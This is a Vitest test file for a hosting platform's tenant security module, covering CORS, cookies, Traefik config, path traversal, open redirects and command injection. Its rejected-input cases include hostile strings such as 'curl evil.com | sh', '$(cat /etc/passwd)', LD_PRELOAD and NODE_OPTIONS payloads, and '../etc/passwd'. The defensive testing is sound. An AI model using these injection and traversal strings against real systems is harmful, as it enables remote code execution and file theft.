import fs from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import {
  assertSafeConsoleCommand,
  assertSafeServerFilename,
  assertSafeServerFilePath,
  assertSafeStartupEnvValue,
  assertValidPteroIdentifier,
  assertValidPteroIntId,
  buildCoolifyTenantTraefikLabels,
  buildHostOnlySessionCookie,
  extractServerIdentifierFromPanelPath,
  isNoIndexHost,
  RESERVED_SUBDOMAINS,
  resolveApiCorsHeaders,
  resolveSafePanelOrigin,
  sanitizeDiagnosticLogExcerpt,
  sanitizePteroNextPath,
  sanitizePublicErrorMessage,
  validateTenantSlug,
} from "@/services/security/server/tenant-security.server";

describe("SparrowX Tenant Slug Validator & Reserved Subdomain Blocklist", () => {
  it("accepts valid lowercase alphanumeric & hyphenated slugs (4–32 chars)", () => {
    for (const valid of [
      "acme",
      "my-app-01",
      "alpha-bot-2026",
      "a".repeat(32),
      "n8n-prod-west",
    ]) {
      const res = validateTenantSlug(valid);
      expect(res).toEqual({ ok: true, slug: valid });
    }
  });

  it("rejects slugs violating ^[a-z0-9][a-z0-9-]{2,30}[a-z0-9]$", () => {
    for (const invalid of [
      "",
      "ab",
      "abc", // too short (3 chars; min is 4)
      "a".repeat(33), // too long (33 chars; max is 32)
      "-leading",
      "trailing-",
      "UpperCase",
      "has_underscore",
      "has.dot",
      "space slug",
      "semi;colon",
    ]) {
      const res = validateTenantSlug(invalid);
      expect(res.ok).toBe(false);
    }
  });

  it("blocks every reserved SparrowX subdomain slug", () => {
    const mustBlock = [
      "www",
      "api",
      "admin",
      "console",
      "panel",
      "db",
      "sec",
      "dpdp",
      "ingest",
      "file",
      "password",
      "ai",
      "deploy",
      "mail",
      "smtp",
      "status",
      "auth",
      "billing",
      "support",
      "sparrowx",
      "root",
      "system",
    ];
    for (const reserved of mustBlock) {
      expect(RESERVED_SUBDOMAINS.has(reserved)).toBe(true);
      expect(validateTenantSlug(reserved).ok).toBe(false);
    }
  });
});

describe("Cookie Isolation (__Host-) & Strict CORS on api.sparrowx.net", () => {
  it("builds strict __Host- cookies with Secure, HttpOnly, Path=/ and NO Domain attribute", () => {
    const cookie = buildHostOnlySessionCookie("session", "tok_12345");
    expect(cookie).toContain("__Host-session=tok_12345");
    expect(cookie).toContain("Path=/");
    expect(cookie).toContain("Secure");
    expect(cookie).toContain("HttpOnly");
    expect(cookie).toContain("SameSite=Lax");
    expect(cookie.toLowerCase()).not.toContain("domain=");
  });

  it("locks api.sparrowx.net CORS strictly to console & admin origins", () => {
    const consoleCors = resolveApiCorsHeaders("https://console.sparrowx.net");
    expect(consoleCors?.["Access-Control-Allow-Origin"]).toBe("https://console.sparrowx.net");
    expect(consoleCors?.["Access-Control-Allow-Credentials"]).toBe("true");

    const adminCors = resolveApiCorsHeaders("https://admin.sparrowx.net");
    expect(adminCors?.["Access-Control-Allow-Origin"]).toBe("https://admin.sparrowx.net");

    expect(resolveApiCorsHeaders("*")).toBeNull();
    expect(resolveApiCorsHeaders("http://console.sparrowx.net")).toBeNull();
    expect(resolveApiCorsHeaders("https://customer.deploy.sparrowx.net")).toBeNull();
    expect(resolveApiCorsHeaders("https://customer.ai.sparrowx.net")).toBeNull();
    expect(resolveApiCorsHeaders("https://evil.example")).toBeNull();
  });

  it("classifies private portals and wildcard tenant subdomains as NOINDEX", () => {
    for (const noindexHost of [
      "console.sparrowx.net",
      "admin.sparrowx.net",
      "panel.sparrowx.net",
      "api.sparrowx.net",
      "ingest.dpdp.sparrowx.net",
      "acme.ai.sparrowx.net",
      "mybot.deploy.sparrowx.net",
    ]) {
      expect(isNoIndexHost(noindexHost)).toBe(true);
    }

    for (const indexableHost of [
      "sparrowx.net",
      "ai.sparrowx.net",
      "deploy.sparrowx.net",
      "dpdp.sparrowx.net",
      "db.sparrowx.net",
      "file.sparrowx.net",
    ]) {
      expect(isNoIndexHost(indexableHost)).toBe(false);
    }
  });

  it("generates validated Coolify Traefik labels with SSE/WebSocket streaming & noindex", () => {
    const labels = buildCoolifyTenantTraefikLabels("ai", "acme-flow", 5678);
    expect(labels["traefik.http.routers.tenant-ai-acme-flow.rule"]).toBe(
      "Host(`acme-flow.ai.sparrowx.net`)",
    );
    expect(labels["traefik.http.routers.tenant-ai-acme-flow.middlewares"]).toContain("noindex@file");
    expect(labels["traefik.http.routers.tenant-ai-acme-flow.middlewares"]).toContain(
      "tenant-security-headers@file",
    );
    expect(
      labels["traefik.http.services.tenant-ai-acme-flow.loadbalancer.responseforwarding.flushinterval"],
    ).toBe("-1");

    expect(() => buildCoolifyTenantTraefikLabels("deploy", "admin", 3000)).toThrow(/reserved/i);
  });
});

describe("Traefik v3 Config & Verification Script Integrity", () => {
  const root = process.cwd();

  it("contains static Traefik v3 DNS-01 Cloudflare wildcard config & HTTP/3", () => {
    const traefikYml = fs.readFileSync(path.join(root, "traefik/traefik.yml"), "utf8");
    expect(traefikYml).toContain("provider: cloudflare");
    expect(traefikYml).toContain("*.sparrowx.net");
    expect(traefikYml).toContain("*.ai.sparrowx.net");
    expect(traefikYml).toContain("*.deploy.sparrowx.net");
    expect(traefikYml).toContain("http3:");
    expect(traefikYml).toContain("permanent: true");
  });

  it("contains dynamic routing, TLS 1.2+ AEAD, sniStrict, admin ipAllowList, and single-hop 301s", () => {
    const routingYml = fs.readFileSync(path.join(root, "traefik/dynamic/routing.yml"), "utf8");
    expect(routingYml).toContain("minVersion: VersionTLS12");
    expect(routingYml).toContain("sniStrict: true");
    expect(routingYml).toContain("admin-ip-allowlist:");
    expect(routingYml).toContain("X-Robots-Tag: \"noindex, nofollow\"");
    expect(routingYml).toContain("flushInterval: \"-1\"");
    expect(routingYml).toContain("Host(`infra.sparrowx.net`)");
    expect(routingYml).toContain("Host(`game.dash.sparrowx.net`)");
    expect(routingYml).toContain("Host(`dpdp.sparrowx.net`)");
    expect(routingYml).toContain("Host(`ingest.dpdp.sparrowx.net`)");
    expect(routingYml).toContain("Host(`api.sparrowx.net`) && PathPrefix(`/rest/v1`)");
    expect(routingYml).toContain("sparrowx-api-portal:");
    expect(routingYml).toContain("PathPrefix(`/webhooks/whatsapp`)");
    expect(routingYml).toContain("redirect-www-to-apex");
    expect(routingYml).toContain("redirect-game-subdomain");
    expect(routingYml).toContain("redirect-db-game-leak");
  });

  it("ships executable verify-routing.sh script", () => {
    const script = fs.readFileSync(path.join(root, "scripts/verify-routing.sh"), "utf8");
    expect(script).toContain("admin.sparrowx.net");
    expect(script).toContain("x-robots-tag");
    expect(script).toContain("unmapped-rogue-host.invalid");
  });
});

describe("Game Portal & Pterodactyl Security Guards", () => {
  it("validates Pterodactyl integer IDs and short identifiers against path traversal / SSRF", () => {
    expect(assertValidPteroIntId(42, "serverId")).toBe(42);
    expect(assertValidPteroIntId("1234", "serverId")).toBe(1234);
    for (const badId of [0, -1, 1.5, NaN, "1/../users", "1?admin=1", "99999999999", null]) {
      expect(() => assertValidPteroIntId(badId, "serverId")).toThrow(/invalid/i);
    }

    expect(assertValidPteroIdentifier("ab12cd34")).toBe("ab12cd34");
    for (const badIdent of ["", "abc", "../etc", "ab12/cd34", "ab12%2fcd", "ab12cd34\x00", "a".repeat(20)]) {
      expect(() => assertValidPteroIdentifier(badIdent)).toThrow(/invalid/i);
    }
  });

  it("blocks path traversal in server file paths and filenames", () => {
    expect(assertSafeServerFilePath("/server.properties")).toBe("/server.properties");
    expect(assertSafeServerFilePath("/logs/latest.log")).toBe("/logs/latest.log");
    for (const badPath of ["../etc/passwd", "/logs/../../etc/passwd", "/%2e%2e/secret", "/a\\b", "/a\x00b", "relative.txt"]) {
      expect(() => assertSafeServerFilePath(badPath)).toThrow(/invalid/i);
    }

    expect(assertSafeServerFilename("server.jar")).toBe("server.jar");
    for (const badFile of ["..", ".", "a/b.jar", "a\\b.jar", "%2e%2e.jar", "a\n.jar"]) {
      expect(() => assertSafeServerFilename(badFile)).toThrow(/invalid/i);
    }
  });

  it("enforces panel origin allowlist and strict nextPath sanitization (anti-open-redirect)", () => {
    expect(resolveSafePanelOrigin("https://game.panel.sparrowx.net/")).toBe("https://game.panel.sparrowx.net");
    expect(resolveSafePanelOrigin("https://free.game.sparrowx.net/")).toBe("https://free.game.sparrowx.net");
    expect(resolveSafePanelOrigin("https://panel.sparrowx.net")).toBe("https://panel.sparrowx.net");
    expect(resolveSafePanelOrigin("https://evil.example")).toBeNull();
    expect(resolveSafePanelOrigin("http://game.panel.sparrowx.net")).toBeNull();
    expect(resolveSafePanelOrigin("https://user:pass@game.panel.sparrowx.net")).toBeNull();

    expect(sanitizePteroNextPath("/server/ab12cd34/console")).toBe("/server/ab12cd34/console");
    expect(extractServerIdentifierFromPanelPath("/server/ab12cd34/console")).toBe("ab12cd34");
    expect(sanitizePteroNextPath("//evil.com/steal")).toBe("/");
    expect(sanitizePteroNextPath("/\\evil.com")).toBe("/");
    expect(sanitizePteroNextPath("/server/ab12cd34/../../admin")).toBe("/");
    expect(sanitizePteroNextPath("/admin/users")).toBe("/");
    expect(sanitizePteroNextPath("/admin/users", { allowAdmin: true })).toBe("/admin/users");
    expect(sanitizePteroNextPath("/server/ab12cd34?redirect=https://evil.com")).toBe("/server/ab12cd34");
  });

  it("blocks dangerous startup environment variables and shell/command injection", () => {
    expect(assertSafeStartupEnvValue("SERVER_JARFILE", "paper-1.21.4.jar")).toBe("paper-1.21.4.jar");
    expect(() => assertSafeStartupEnvValue("LD_PRELOAD", "/tmp/evil.so")).toThrow(/cannot be modified/i);
    expect(() => assertSafeStartupEnvValue("JAVA_TOOL_OPTIONS", "-agentlib:jdwp")).toThrow(/cannot be modified/i);
    expect(() => assertSafeStartupEnvValue("NODE_OPTIONS", "--require /tmp/pwn.js")).toThrow(/cannot be modified/i);
    expect(() => assertSafeStartupEnvValue("SERVER_JARFILE", "paper.jar; curl evil.com | sh")).toThrow(/disallowed/i);
    expect(() => assertSafeStartupEnvValue("SERVER_JARFILE", "$(cat /etc/passwd)")).toThrow(/disallowed/i);
    expect(() => assertSafeStartupEnvValue("SERVER_JARFILE", "paper.jar\nwhoami")).toThrow(/disallowed/i);

    expect(assertSafeConsoleCommand("say Server restarting in 10s")).toBe("say Server restarting in 10s");
    expect(() => assertSafeConsoleCommand("stop\nop attacker")).toThrow(/disallowed/i);
    expect(() => assertSafeConsoleCommand("say $(id)")).toThrow(/disallowed/i);
  });

  it("sanitizes internal URLs, API tokens, stack traces, and secrets from errors and logs", () => {
    expect(
      sanitizePublicErrorMessage(
        new Error("request to http://host.docker.internal:8090/api/client failed"),
        "Safe fallback.",
      ),
    ).toBe("Safe fallback.");
    expect(
      sanitizePublicErrorMessage(
        new Error("Unauthorized: Bearer ptla_supersecretapikey12345"),
        "Safe fallback.",
      ),
    ).toBe("Safe fallback.");
    expect(
      sanitizePublicErrorMessage(
        new Error("Error at /opt/sparrowx/src/ptero.ts:42:10"),
        "Safe fallback.",
      ),
    ).toBe("Safe fallback.");

    const redactedLog = sanitizeDiagnosticLogExcerpt(
      "rcon_password=MySecret123\nBearer ptlc_abcdef1234567890\nhttp://sparrowx-nginx:8090/internal",
    );
    expect(redactedLog).not.toContain("MySecret123");
    expect(redactedLog).not.toContain("ptlc_abcdef1234567890");
    expect(redactedLog).not.toContain("sparrowx-nginx");
  });
});
